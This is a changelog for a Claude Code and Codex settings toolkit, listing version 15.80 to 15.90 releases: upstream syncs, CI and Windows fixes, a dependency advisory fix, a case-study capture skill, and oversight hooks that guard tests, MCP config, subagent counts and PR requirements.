The settings reference now explains why sessions with long-running subagents use more tokens than `bun run tokens` shows. Claude Code re-sends each running subagent's whole conversation every 30 seconds to write its 3-5 word status line. These calls never reach the transcripts, and no documented setting turns them off.

**Changed:**
- `docs/settings-reference.md`: a `CLAUDE_CODE_AGENT_PROGRESS_SUMMARIES` row describes the `agent_summary` calls, what is known of their cost (anthropics/claude-code#86879), that neither that variable nor `CLAUDE_CODE_FORK_SUBAGENT=0` turns them off, and that cc-settings changes no default until upstream ships a supported switch.

## [15.90.7] — 2026-10-29

The Windows test job on `main` stops failing on slow tests that start git or bun. Under `bun test --parallel` the runner is busy enough that a few of these tests took longer than Bun's five-second default, and a different few failed on each run.

**Fixed:**
- `tests/codex-run-worker.test.ts`, `tests/codex-verify.test.ts`, `tests/linear-map.test.ts`: each file sets a 30-second default timeout, as `tests/codex-install.test.ts` already does for its installer runs.

## [15.90.6] — 2026-10-29

Font subsetting has a written procedure that an agent follows when making a site's fonts smaller. It shrinks font bytes while keeping rendering identical, and proves that with before/after pixel diffs. The `/audit` performance playbook's font step links to it instead of carrying its own shorter version.

**Changed:**
- `docs/performance-reference.md`: new "Subsetting fonts without changing rendering" section. It covers measuring first, finding the characters, axes and features in use (including inline styles and the U+2010 hyphen from `hyphens: auto`), cutting to a preloaded core file plus an extended file behind `unicode-range`, the fallback-face and OFL Reserved Font Name traps, the pixel-diff proof, and a hand-run script with a `--check` mode for knowing when to rerun it.
- `skills/audit/references/performance-playbook.md`: step 5 points to that section and keeps its measured numbers and `next/font/local` details.

## [15.90.5] — 2026-10-29

Notes shared with `/share-learning` show up in team-knowledge's INDEX.md again. That repo no longer regenerates the index after a merge, because its `main` only accepts PRs, and its lint now fails a PR whose INDEX.md is stale. The skill now regenerates the index on the note's branch before opening the PR.

**Changed:**
- `skills/share-learning/SKILL.md`: after writing the note, clone the branch, run `scripts/build-index.ts` and `scripts/lint.ts`, and commit the new INDEX.md to the branch. The skill may now run `mktemp`, `gh repo clone`, and exactly those two `bun` commands.

## [15.90.4] — 2026-10-28

The test suite runs about twice as fast, and CI now fails a PR when a dependency has a known vulnerability. `bun test --parallel` spreads the test files across one worker per CPU core: two local runs took 242 s and 252 s, against 375 s and 516 s run serially, with all 3101 tests passing. The zod advisory fixed in 15.90.3 sat open for five days as a Dependabot alert; `bun audit` in the lint job would have failed the next PR instead.

**Changed:**
- `package.json`: `bun run test` runs `bun test --parallel`.
- `.github/workflows/ci.yml`: the `test` job runs `bun test --parallel`, and the `lint` job runs `bun audit`.
- `.claude/AGENTS.md`: the Tests line names `bun run test`.

**Files changed:**
- package.json, .github/workflows/ci.yml, .claude/AGENTS.md
- plugin.json, .claude-plugin/plugin.json, src/setup.ts
- CHANGELOG.md

## [15.90.3] — 2026-10-28

Zod moves to 4.6.7, which closes a high-severity advisory (GHSA-mrhx-c7xc-m3w5): Zod before 4.6.6 can exhaust memory while validating an oversized constrained collection. cc-settings validates settings, profiles, permissions, MCP config and team-knowledge notes with Zod, and the notes come from a shared repo.

**Fixed:**
- `package.json`, `bun.lock`: `zod` 4.4.3 to 4.6.7. `bun audit` reports no vulnerabilities, and the generated `schemas/*.schema.json` are unchanged.

**Files changed:**
- package.json, bun.lock
- plugin.json, .claude-plugin/plugin.json, src/setup.ts
- CHANGELOG.md

## [15.90.2] — 2026-10-28

Sync with Claude Code 2.1.312 and Codex 0.165.0. Five env vars are tracked, two docs rows are updated, and nothing is removed.

**Adopted:**
- `CLAUDE_CODE_DISABLE_REFUSAL_FALLBACK` and `CLAUDE_CODE_SIMPLE_SYSTEM_PROMPT` (Claude Code 2.1.312), `CLAUDE_CODE_MODEL_CATALOG` and `CLAUDE_CODE_SYNC_SKILLS` (2.1.311), and `DISABLE_COMPACT`, which settings can now only turn on (2.1.311). Tracked in `upstream/claude-code-manifest.json` and documented in `docs/settings-reference.md`; cc-settings sets none of them.

**Docs only:**
- `docs/frontmatter-reference.md`: a subagent's `autoCompactWindow` now lowers a window set by `CLAUDE_CODE_AUTO_COMPACT_WINDOW` (2.1.312).
- `CLAUDE-FULL.md`: `ultrathink` runs its turn at xhigh effort (2.1.311).

**Deletions / Native-now-redundant:** none. The 2.1.311 fix for `SubagentStop` hooks firing about twice a minute means `swarm-log.ts` now logs one stop per subagent; there was no workaround to remove. Codex 0.165.0 (GPT-6.1 Terra, memory v2 by default, Vertex provider) and the Codex app changelog touch no installer surface.

**Files changed:**
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `docs/frontmatter-reference.md`
- `CLAUDE-FULL.md`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`
- `CHANGELOG.md`

## [15.90.1] — 2026-10-23

The post-edit hook no longer reformats files in repos that don't use Biome. Whenever `biome` was installed globally, the hook ran `biome check --write` on every edited JS, TS, JSON and CSS file. In a repo with no `biome.json`, Biome formats with its defaults (tabs, double quotes), so every Edit in an oxfmt or Prettier repo came back rewritten and had to be reformatted by hand.

**Fixed:**
- `src/scripts/post-edit.ts`: formats only when a `biome.json` or `biome.jsonc` exists between the edited file and its repo root.
- `tests/scripts-smoke.test.ts`: asserts a file in a repo without a Biome config is left byte-identical, and one in a repo with a config is formatted.

**Files changed:**
- src/scripts/post-edit.ts
- tests/scripts-smoke.test.ts
- package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.90.0] — 2026-10-23

`/case-study` now covers browser games and app-like flows, and its boards become something to play with. A game is captured by a script that plays it with real keys and clicks, frame-perfect, logging every beat so clips and soundtracks follow the real game; the board rebuilds the project's own characters, levels, mini-games and music logic as playable pieces. Captures can no longer write to a client's production: score uploads, sign-up leads and analytics are blocked or answered inside the capture browser.

**Added:**
- `scripts/browser/timers.js` (`TIMERS=1`): puts `setTimeout` / `setInterval` on the virtual clock, so movement, countdowns and game timers stay in step with the captured frames.
- `scripts/browser/netguard.js` (`BLOCK` / `FAKE_OK`): fails or locally answers requests that would write to production; as a task it guards an already-loaded page and proves the stub answers.
- `examples/play-template.js`: scripted play for games and app journeys, reading the screen each frame and logging clicks, keys, phases and sounds by frame.
- `scripts/media/join_takes.py`: stitches a take that was fixed and continued on the same page.
- "Playable pieces" in `references/board.md`: what to rebuild, how to build it from the project's assets and logic, how it behaves on the page, and how to test it.
- SKILL.md: a games row in the project table, game and app-journey captures, sprite-sheet exports, and recon checks for a stale checkout and for requests that write to production.

**Changed:**
- `boot.js` sizes the headless window so every page is 1920x1080 (the content area was 1920x993 for tasks without their own viewport), and takes `TIMERS`, `BLOCK` and `FAKE_OK`; `cold.js` takes them too.
- Gotchas cover writes to production, a local branch behind what shipped, the headless content area, timers racing ahead, scripted-player traps (labels that reappear, centred inputs, client-side validation), and a second capture browser for long takes.

**Fixed:**
- `tokens.js` keeps `next/font` faces (`__Name_hash`), which were filtered out as framework overlays.
## [15.89.2] — 2026-10-23

The Codex bridge now works on Windows, and the full Windows test suite passes on main again. `codex-run.ts exec`, `ask` and `review` could not start Codex on Windows at all, because Bun refuses newlines and cmd.exe metacharacters in arguments to the `codex.cmd` shim, and every prompt has newlines. The full Windows suite runs only on pushes to main, so this showed up there on every push since at least 2026-10-21 and on no PR.

**Fixed:**
- `src/lib/codex.ts`: the prompt goes to Codex on stdin (`codex exec -- -`) instead of as an argument. It still cannot be read as a flag.
- `tests/support/proc.ts`: `spawnCapture` drops an inherited variable when a test overrides it under any casing. Windows ignores case in variable names, so the inherited `Path` beat the test's `PATH` and 10 Linear map cache tests ran the runner's real `gh` instead of the fake.
- `tests/tsc-lib.test.ts`: the `runTsc` test finds the search path under `PATH` or `Path`.
- `tests/linear-gate.test.ts`: the relative `--body-file` fixture builds its path with `path.join`, matching what the hook looks up on Windows.
- `tests/codex-run-worker.test.ts`: asserts the prompt arrives on stdin.

**Files changed:**
- src/lib/codex.ts
- tests/support/proc.ts
- tests/tsc-lib.test.ts
- tests/linear-gate.test.ts
- tests/codex-run-worker.test.ts
- package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.89.1] — 2026-10-23

Draft PRs no longer run the slow test jobs. CI skips the `test` matrix (Ubuntu and macOS, about 7 to 11 minutes each) and the Windows `install-e2e` job (about 8 minutes) while a PR is a draft, and runs them when the PR is marked ready for review. Typecheck, lint, schemas, upstream-scan and the setup bootstrap smoke tests still run on drafts, and pushes to main still run the full suite on all three platforms. The org `ci-gate` runs its own typecheck and does not wait on these jobs, so a draft cannot get stuck.

**Changed:**
- `.github/workflows/ci.yml`: `ready_for_review` added to the `pull_request` trigger types, so leaving draft starts the skipped jobs; `test` and `install-e2e` skip when `github.event.pull_request.draft` is true.

**Files changed:**
- `.github/workflows/ci.yml`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)

## [15.89.0] — 2026-10-23

Every PR in a repo with a Linear team now carries a Linear issue, and a background `linear` agent keeps that issue in step with the work. Until now only `/ship` created an issue, so PRs opened any other way, including by `/cc sync`, went out with no ticket, and nothing updated an issue after it was filed.

**Added:**
- `src/hooks/linear-gate.ts`, a PreToolUse (Bash) handler in the dispatcher. It blocks `gh pr create`, and `gh pr edit` with a title, when the repo maps to a Linear team in `~/.claude/linear-teams.json` or the team-knowledge `linear-map.json`, and no issue of that team is in the title, body, body file or branch. The block reason names the team and project and points at the ship skill's "Linear issue" step. Unmapped repos and repos mapped to `null` pass. `CC_SKIP_LINEAR=1` in front of the command lets one PR through when Linear is unreachable.
- `agents/linear.md`, a Claude-only background agent on Sonnet 5.5. At each milestone (`start`, `pr-opened`, `ci`, `merged`, `follow-up`, `reconcile`) it finds or creates the issue through ship's "Linear issue" step, moves its status, ticks a `## Progress` checklist, posts one progress comment, and files follow-up issues for deferred work. It cannot edit files, and it is excluded from Codex.
- `CLAUDE-FULL.md`: a routing row and paragraph telling the main session to spawn `linear` at each milestone. `/ship` and `/build` run as forks and cannot spawn it, so ship's inline step stays as their fallback.
- `evals/cc-sync-linear-issue`: `/cc sync` gets its issue from the `linear` agent before opening its PR.

**Changed:**
- `skills/cc/SKILL.md` Phase 8 spawns `linear` (`start`, then `pr-opened`) and puts the ID in the PR title and a `Fixes` line in the body.
- `skills/ship/SKILL.md`: when Linear is unreachable, ship reruns `gh pr create` with `CC_SKIP_LINEAR=1` and reports the PR has no issue.
- Claude managed-files manifest v33 installs the hook in both profiles and the agent in the full profile.

**Files changed:**
- `src/hooks/linear-gate.ts`, `src/hooks/dispatch.ts`
- `src/lib/claude-managed-file-manifests.ts`
- `tests/linear-gate.test.ts`, `tests/install-e2e.test.ts`
- `skills/cc/SKILL.md`, `skills/ship/SKILL.md`, `evals/cc-sync-linear-issue/`
- `docs/hooks-reference.md`, `hooks/README.md`
- `agents/linear.md`, `CLAUDE-FULL.md`, `src/lib/codex-install-state.ts`
- `docs/feature-agents-guide.md`, `docs/agent-models.md`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`
- `CHANGELOG.md`

## [15.88.0] — 2026-10-23

`/case-study` now delivers a colours and typography set with every case study: the palette, each theme, a specimen per typeface, the defined type scale and the text styles the live site really uses, rendered as 16:9 sheets in the project's own fonts. Masters now go to the studio's case-study Drive, one folder per project, and the board links to it. Lessons from running it on two more projects are folded in too: capturing locally when production is down, multi-page app-like sites, scripted pointer journeys, lit PBR models in Blender, and fixes found along the way.

**Added:**
- `scripts/browser/tokens.js`: reads the live site's font faces, rendered text styles, colour custom properties and colours in use.
- `scripts/browser/specimens.js`: 16:9 colour and type sheets from those tokens, optionally named from a curated `design.json`.
- `examples/design-template.json`: the curated palette, themes, typefaces and scale.
- `scripts/browser/interact.js`: clicks, moves, drags and keys at exact frames on the frozen clock, for hover and click captures with sound.
- `scripts/browser/origin-swap.js`: captures a local build whose media CDN only serves the production origin, without changing the project or the CDN.
- SKILL.md phase 8, "Colours and typography", and a matching board section in `references/board.md`.
- `scripts/media/drive_upload.sh`: uploads a project's masters to its folder under the case-study Drive root (reusing a folder with the project's name) via rclone, and prints the folder URL for the board. The root comes from `CASE_STUDY_DRIVE_ROOT`, which is required and kept out of the repo, and `--immutable` stops the run rather than overwrite a file that changed.
- `scripts/browser/cold.js`: records from first paint, so preloaders and intros come out frame-perfect; `HIDE` removes dev overlays and consent banners from frame one.
- `scripts/browser/spin.js`: an in-browser turntable of a live object, for 3D subjects with no model file.

**Changed:**
- Recon also locates design tokens, and covers running locally when production is down (stale CMS token, origin-locked CDN).
- `boot.js` takes a `COOKIES` env, to pin a randomly picked theme or skip an intro.
- `layers.js` adds `onlyDeep` / `showDeep` / `restoreDeep` for scenes nested several groups deep, and `map.js` prints up to eight levels.
- `turntable.py` builds lit materials from a texture set the site loads in code (`--pbr`), with an HDRI (`--hdri`) for reflections.
- `interact.js` aims clicks by CSS selector and adds drags and wheel events, so a whole multi-page journey can be recorded as one take.
- `goto.js` / `film.js` scroll an inner element with `SCROLLER` (Lenis wrappers); `tokens.js` visits several pages (`PAGES`) and hides overlays (`HIDE`).
- `chrome.sh` refuses a port another session's browser already holds; `rec.js` stops with a clear message when the hook is missing.
- Phase 10 uploads to Drive and links the folder from the board; gotchas cover Vite dev reloads, env-gated local builds, post-campaign production
  builds, shared ports, uniforms hidden on `_uniforms` or in compiled shaders, apps that reset `visible`, layers inside one shader, consent
  banners, SPAs that answer 200 for removed routes, user content in captures, and licence tags on music.
- `recipe-template.js` gains a pattern for taking apart one material that composites several layers in its shader; the board opens scrubbers
  on the finished frame, labels repo-build vs production items, and keeps licensed music off.

**Fixed:**
- `cut_film.sh`: ffmpeg no longer swallows the clip list after the first clip, and still timestamps are formatted for ffmpeg.
- `export_svgs.js`: SVGs that use `currentColor` rasterise in a chosen ink instead of black.
- `hook.js` steps off-DOM videos (WebGL video textures) with the frozen clock and fires `ended` on non-looping ones.
- `sheet.sh` samples image sequences like videos (it showed only the first frames) and grows rows to fit.
- `specimens.js` quotes `font-variation-settings` safely, so condensed variable fonts render condensed.
- `export_sounds.sh` accepts m4a, aac, flac, opus and webm, saves each file's embedded tags, and warns when they read like a licence restriction.
- `prelude.js` `pick()` also finds one-mesh scenes (a background pass), so recipes can target them.
- Manifest v32 and runtime manifest v24 install the eight new files.

**Files changed:**
- `skills/case-study/`
- `src/lib/claude-managed-file-manifests.ts`, `src/lib/codex-runtime-manifests.ts`
- `tests/install-e2e.test.ts`
- `docs/skills.md`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`
- `CHANGELOG.md`

## [15.87.2] — 2026-10-23

Sync with Claude Code 2.1.309 and Codex 0.164.0. One new env var is tracked, two docs rows are updated, and nothing is removed.

**Adopted:**
- `CLAUDE_CODE_DISABLE_ULTRAREVIEW_TRUST_CHECK` (Claude Code 2.1.309): `claude ultrareview` now requires workspace trust, and scripts skip the check with this variable or `--trust-workspace`. Tracked in `upstream/claude-code-manifest.json` and documented in `docs/settings-reference.md`; cc-settings does not set it.

**Docs only:**
- `docs/settings-reference.md`: `axScreenReader` and `CLAUDE_AX_SCREEN_READER` apply only from user, managed or `--settings` settings (2.1.307), and the new `claude_code.safety_event` OTel event (2.1.307) is noted.

**Deletions / Native-now-redundant:** none. Codex 0.164.0 and the Codex app changelog brought nothing that touches an installer surface.

**Files changed:**
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`
- `CHANGELOG.md`

## [15.87.1] — 2026-10-22

Setup now installs the `/case-study` skill. v15.87.0 shipped the skill in the repo but left its files off both install lists, so setup reported success and `~/.claude/skills/case-study` never appeared.

**Fixed:**
- `src/lib/claude-managed-file-manifests.ts`: manifest v31 adds the 35 `skills/case-study/` files to the full profile.
- `src/lib/codex-runtime-manifests.ts`: runtime manifest v23 adds the same files to the Codex runtime.

**Added:**
- `tests/skill-install-coverage.test.ts`: fails when a tracked file under `skills/` is missing from either install list.

**Files changed:**
- `src/lib/claude-managed-file-manifests.ts`
- `src/lib/codex-runtime-manifests.ts`
- `tests/skill-install-coverage.test.ts`, `tests/install-e2e.test.ts`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`
- `CHANGELOG.md`

## [15.87.0] — 2026-10-22

New `/case-study` skill turns a shipped site into raw material for a studio case study: frame-perfect 16:9 clips per chapter and transition, layer-by-layer scene decompositions, Blender turntables and clay/wire/bake renders, every sound and image asset as its own file, and a shareable board. It works on three.js and other WebGL sites as well as plain DOM, GSAP and Lottie sites, and skips the phases a project has no material for.

**Added:**
- `skills/case-study/` with its browser capture rig, media scripts, Blender runner, references and templates; registered in `ACTIVE_SKILLS`.
- `evals/case-study-dom-site-plan/`: a DOM-only site must skip Blender and the 3D tools, deliver separate 16:9 masters next to the project, and leave the repo clean.
- `docs/skills.md` row for the skill.

**Changed:**
- The managed library is now 25 skills: `SKILL_COUNT_BASELINE` in `src/lib/lint-skills.ts`, and the counts in `README.md`, `MANUAL.md` and `.claude/AGENTS.md`.
- The skill's install steps use `bun add --cwd` and `bunx` instead of `npm i --prefix` and `npx`.

**Files changed:**
- skills/case-study/ (new)
- evals/case-study-dom-site-plan/ (new)
- src/lib/managed-skills.ts
- src/lib/lint-skills.ts
- docs/skills.md
- README.md
- MANUAL.md
- .claude/AGENTS.md
- package.json, .claude-plugin/plugin.json, plugin.json, src/setup.ts

## [15.86.1] — 2026-10-21

The skill trigger check costs about 20% less per prompt set, because its runs no longer pay for cache writes they never read back (OSS-50).

**Cause:** Claude Code puts the user prompt ahead of the skill listing and session context, and caches only at the end of the system prompt and the end of the message. Every new prompt therefore rewrote about 23k tokens at the cache-write price. SessionStart hook output was not the cause; it is about 4k of the 36k characters after the prompt.

**Changed:**
- `src/scripts/eval-triggers.ts` sets `DISABLE_PROMPT_CACHING=1` for its `claude -p` runs. A 20-prompt run of `fix` cost $1.13 against $1.42 during calibration, with the same results (recall 100%, false triggers 0%). The default cost cap drops from $7 to $5.
- `.claude/AGENTS.md`: the trigger-check cost is now about $3.40 for 20 prompts at 3 runs (est.).

**Files changed:**
- `src/scripts/eval-triggers.ts`
- `.claude/AGENTS.md`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`
- `CHANGELOG.md`

## [15.86.0] — 2026-10-21

When you resume a session whose prompt cache has expired, you now see what the first message will cost before you send it, and the skill trigger check has real thresholds for three skills (OSS-48, OSS-49).

**Hooks:**
- `src/hooks/cache-cold.ts` also runs on SessionStart with matcher `resume|fork`. When Claude Code reports `prompt_cache_likely_expired` with 100K tokens or more of context, it shows you the idle gap, the size and Claude Code's own cost estimate as a `systemMessage`. A marker in `~/.claude/tmp` stops your first message from warning about the same gap again. `session-start.ts` no longer prints the model-only `[cache]` line. (OSS-48)

**Evals:**
- `evals/triggers/` has calibrated prompt sets for `fix`, `codex` and `refactor` (20 prompts, 3 runs each, about $4.25 per set). Measured recall: fix 93%, codex 97%, refactor 78% (after dropping one prompt that correctly loaded `/hook`); false triggers 0% for all three. Thresholds sit about one prompt below the measured rate. Refactor misses "move X out of Y" and "pull duplicated code into one function" phrasings, which a future description edit can target. (OSS-49)

## [15.85.0] — 2026-10-21

Nine improvements from the October research backlog (OSS-34 to OSS-40, OSS-42, OSS-43). You now get a warning before a message re-sends an expired cache at full price, agents need your OK to change MCP or plugin config, and pushes block when a critical skill eval regresses.

**Hooks:**
- `src/hooks/cache-cold.ts` (UserPromptSubmit): when the last reply is older than the cache TTL (1 hour, or 5 minutes for 5-minute cache writes) and the context is 100K tokens or more, it shows you the re-send size and cost, with a pointer to `/clear` and `/handoff`. It reads only the last 4 MiB of the transcript and never blocks. On resume, `session-start.ts` adds a `[cache]` line with the idle gap. `HookIO` gains `notice()`, which the dispatcher sends as a user-only `systemMessage`. (OSS-34)
- Edits to `.mcp.json` and plugin manifests, `cp`/`mv`/`ln` onto them, and `claude mcp add`/`remove` or `claude plugin install` now ask first (`config/30-permissions.json`). `src/hooks/config-guard.ts` asks on what the globs can't match: redirects, `tee`, `sed -i`, `perl -i`. (OSS-42)

**Codex:**
- `codex-run.ts exec` makes Codex return a JSON result (status, branch, commit, files_changed, verify_cmd, verify_result, blockers) through `--output-schema` and prints `ready: yes|no` after checking the claim against the working tree. `--expected <minutes>` reports a silent worker as stalled at 3x that. Implementer reports end with the same JSON block. (OSS-35)
- `bun run tokens` adds a Codex section from `$CODEX_HOME` rollouts, counted per response and split by model. It shows tokens only, since no OpenAI price is confirmed. (OSS-36)

**Evals:**
- `eval-changed.ts --base-arm` blocks when a case tagged `critical` passed every base run and failed a candidate run, or when the branch deletes or renames a case for a changed skill. `evals/quarantine.json` holds flaky cases with an owner and an expiry date; an expired entry blocks. `--runs N` repeats each case. (OSS-37)
- `eval-changed.ts --triggers` runs `src/scripts/eval-triggers.ts` for skills whose description changed: prompts from `evals/triggers/<skill>.json`, Skill as the only tool, recall and false-trigger rate. Only `fix` has a prompt set, and its thresholds are not calibrated yet. (OSS-40)

**Skills and agents:**
- `/orchestrate` caps fix rounds at five per task (rounds 4-5 on a fresh Fable implementer), settles conflicts with one-line rulings, and gives the reviewer the diff against a recorded base. `agents/reviewer.md` treats the implementer's report as unverified claims. (OSS-38)
- `/audit` runs `src/scripts/grade-findings.ts`, which downgrades a CONFIRMED finding with no file:line to PLAUSIBLE. (OSS-39)
- `/build` has a fresh agent read the spec before GO and list the questions it would have to guess. (OSS-43)
- `/review-batch` builds cards from the diff and the worker's JSON result, not its prose report. `/codex` documents the `ready` line.

The managed-file manifest moves to v30 for the four new installed files.

**Files changed:**
- src/hooks/cache-cold.ts, src/hooks/config-guard.ts, src/hooks/dispatch.ts, src/lib/cache-cold.ts, src/lib/hook-runtime.ts, src/scripts/session-start.ts, config/30-permissions.json
- src/lib/codex.ts, src/scripts/codex-run.ts, src/lib/token-usage.ts, src/scripts/token-report.ts
- src/lib/eval-gate.ts, src/scripts/eval-changed.ts, src/scripts/eval-triggers.ts, evals/quarantine.json, evals/triggers/fix.json
- src/scripts/grade-findings.ts, skills/orchestrate/SKILL.md, skills/audit/SKILL.md, skills/build/SKILL.md, skills/review-batch/SKILL.md, skills/codex/SKILL.md, agents/reviewer.md, agents/implementer.md
- evals/audit-grounding-downgrade, evals/build-cold-reader-gate, evals/orchestrate-fix-round-cap, evals/orchestrate-ruling-not-stall, evals/review-batch-report-unverified
- tests: cache-cold, config-guard, dispatch, settings-merge, codex, codex-run-worker, token-usage, token-report-codex, eval-scripts, grade-findings, install-e2e
- docs/hooks-reference.md, docs/settings-reference.md, docs/codex-bridge.md, docs/skill-authoring.md, hooks/README.md, .claude/AGENTS.md
- src/lib/claude-managed-file-manifests.ts, CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.84.0] — 2026-10-21

Agents can no longer open a PR that changes styles or markup without either a before/after image or a "Screenshots: before/after needed" line for the author. `rules/git.md` already asked for that line, because agents cannot attach images through `gh`; until now nothing checked it.

**Added:**
- `src/hooks/visual-proof.ts`, run by the PreToolUse dispatcher on Bash calls. It reads the body of `gh pr create`, or of `gh pr edit` when the body changes, and blocks with a `[Visual Proof]` reason when the branch changes `.css`, `.scss`, `.tsx`, `.jsx`, `.vue`, `.svelte`, `.astro` or `.html` files and the body has neither an image with an absolute URL nor the screenshots line. Images on raw.githubusercontent.com don't count, because those links break until the branch merges. When the body can't be read (`--fill`, `--web`, an editor, stdin), the command goes through.
- The managed-file manifest moves to v29 so existing installs receive the new hook file.

**Limits:**
- `gh pr edit` that names a PR by number, URL or branch is not checked, because the local diff says nothing about that PR. `--head` is ignored; the diff always ends at the local `HEAD`.
- Bodies passed through `$(cat <<EOF ...)` or stdin are not checked. `rules/git.md` tells agents to use `--body-file <path>`, which is checked.
- `.tsx` and `.jsx` count as design files even when a change only touches logic.

Idea from fcakyon/claude-codex-settings (`require_visual_proof.py`).

**Files changed:**
- src/hooks/visual-proof.ts, src/hooks/dispatch.ts, src/lib/claude-managed-file-manifests.ts
- tests/visual-proof.test.ts, tests/dispatch.test.ts, tests/install-e2e.test.ts
- docs/hooks-reference.md, hooks/README.md
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.83.0] — 2026-10-21

Claude Code now asks you once a session has started 30 subagents, and again at 45, 60 and every 15 after. Claude Code removed its own 200-subagent lifetime cap in 2.1.224, so a fan-out stuck in a loop could keep spawning agents with nothing to stop it. The hook never blocks, because Workflows and ultracode legitimately start dozens of agents.

**Added:**
- `src/hooks/spawn-cap.ts`, run by the PreToolUse dispatcher on Agent and Task calls. Each call appends a token line to `~/.claude/tmp/spawn-count-<hash>.log` and takes its line's position as its count, then asks with a `[Spawn Cap]` reason at each threshold. A session's first spawn deletes count files older than 7 days. Any error lets the call through.
- A third PreToolUse dispatcher entry in `config/40-hooks.json` with matcher `Agent|Task`. Existing installs pick it up on the next `setup.sh` run; an interactive setup asks before adopting it.
- The managed-file manifest moves to v28 so existing installs receive the new hook file.

**Limits:**
- Agents started by a Workflow script don't go through the Agent tool, so they aren't counted.
- A payload without a session id is not counted.

Idea from karanb192/claude-code-hooks (`plugins/subagent-spawn-cap`).

**Files changed:**
- src/hooks/spawn-cap.ts, src/hooks/dispatch.ts, config/40-hooks.json
- src/lib/claude-managed-file-manifests.ts, src/scripts/hook-bench.ts
- tests/spawn-cap.test.ts, tests/dispatch.test.ts, tests/settings-merge.test.ts, tests/install-e2e.test.ts
- docs/hooks-reference.md, hooks/README.md
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.82.1] — 2026-10-21

Skill evals now judge with Fable 5.1, in both `bun src/scripts/eval-changed.ts` and `eval-ablate.ts`. The cases run on Sonnet 5.5, and a judge from the same model tends to grade that model's answers favorably. On the `freeze-set-boundary` case, both judges gave the same verdicts (with the skill 3 of 3 pass, without it 3 of 3 fail). The judge cost rose from $0.009 to $0.065 and the whole run from $0.18 to $0.21.

The agent under test cannot read its own graders: `claude plugin eval` puts the `evals/` folder in the sandbox's `denyRead` list, and a probe case that tried to read its `graders/criteria.md` was refused. So no answer-key leak check was added.

If `eval-ablate.ts --model` names Fable itself, Opus 5.5 judges instead, so the judge never matches the answer model.

Idea from trailofbits/skills (`plugins/code-improver/evals`).

**Files changed:**
- src/scripts/eval-changed.ts, src/scripts/eval-ablate.ts, tests/eval-scripts.test.ts
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.82.0] — 2026-10-21

Claude Code now asks you before an agent skips, deletes, or renames away a test. AGENTS.md has long made relaxing or skipping assertions to get a green suite a merge blocker; until now nothing enforced it.

**Added:**
- `src/hooks/test-protect.ts`, run by the PreToolUse dispatcher on Bash, Edit and Write. It asks for approval, with a `[Test Guard]` reason, when an Edit or Write adds a skip marker (`.skip(`, `.only(`, `xit(`, `@Disabled`, `t.Skip(`, `pytest.skip(` and others) to a test file, or a command deletes a test file (`rm`, `git rm`, `find` with `-delete`) or moves it where no test runner picks it up (`.bak`, `.disabled`, out of the test folder or the project). It does not catch an edit that deletes assertions without adding a skip marker. It asks instead of blocking because deleting the tests of removed code is legitimate. Writing a new test file passes silently, and any error lets the call through.
- PreToolUse handlers can ask instead of block. `HookIO.ask(reason)` in `src/lib/hook-runtime.ts`, and the dispatcher answers with one `permissionDecision: "ask"` envelope that also carries any `additionalContext`. A block still wins over an ask.
- The managed-file manifest moves to v27 so existing installs receive the new hook file.

Idea from karanb192/claude-code-hooks (`plugins/protect-tests`).

**Files changed:**
- src/hooks/test-protect.ts
- src/hooks/dispatch.ts
- src/lib/hook-runtime.ts
- src/lib/claude-managed-file-manifests.ts
- tests/test-protect.test.ts, tests/dispatch.test.ts, tests/install-e2e.test.ts
- docs/hooks-reference.md, hooks/README.md
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.81.0] — 2026-10-21

Sync with Claude Code v2.1.306. Codex v0.163.0 and the Codex app changelog have nothing new through 2026-10-21. The settings schema accepts one new sandbox key, one env var is now tracked, and the MCP allowlist docs are updated.

**Adopted:**
- `sandbox.allowNestedUserNamespaces` (Claude Code 2.1.305) is in the settings schema and the sandbox table in `docs/settings-reference.md`. On Linux it lets sandboxed commands create user namespaces, which Chromium and rootless podman need. Upstream warns that this lets those commands get around the sandbox's file protections, so cc-settings never sets it.
- `CLAUDE_CODE_RETRY_WATCHDOG_USAGE_LIMIT_RECHECK_MS` (2.1.305) is in the env table and `knownEnvVars`. It lets unattended retry mode notice a usage limit that lifted before its reset. cc-settings does not set it.

**Docs:**
- `allowedMcpServers` no longer filters `managed-mcp.json` stdio servers that use `${VAR}` only in `env` (2.1.305). To keep one of those servers off, list it in `deniedMcpServers`.

**Files changed:**
- src/schemas/settings.ts
- schemas/settings.schema.json
- docs/settings-reference.md
- upstream/claude-code-manifest.json
- upstream/codex-manifest.json
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.80.2] — 2026-10-20

Skill evals now judge with Sonnet 5.5 instead of Haiku 4.5, in both `bun src/scripts/eval-changed.ts` and `eval-ablate.ts`. Haiku, voting without reasoning, failed correct replies often enough to block pushes. Over 8 runs of one case the two judges cost about the same ($1.15 and $1.18), since the agent run makes up most of the cost.

25 eval cases for skills that run in a forked context (`context: fork`) now tell the agent to pass the whole message as the skill's argument. A forked skill sees only its argument, so a bare call left the agent answering on its own and the case graded that answer, not the skill. `bun run lint:skills` now fails a forked skill's case whose prompt lacks the instruction.

`/context-doc` opens with exactly one question and no side requests. It allowed up to four questions per round and said to open with one, and agents took the four. Its eval case went from 0 of 3 to 3 of 4.

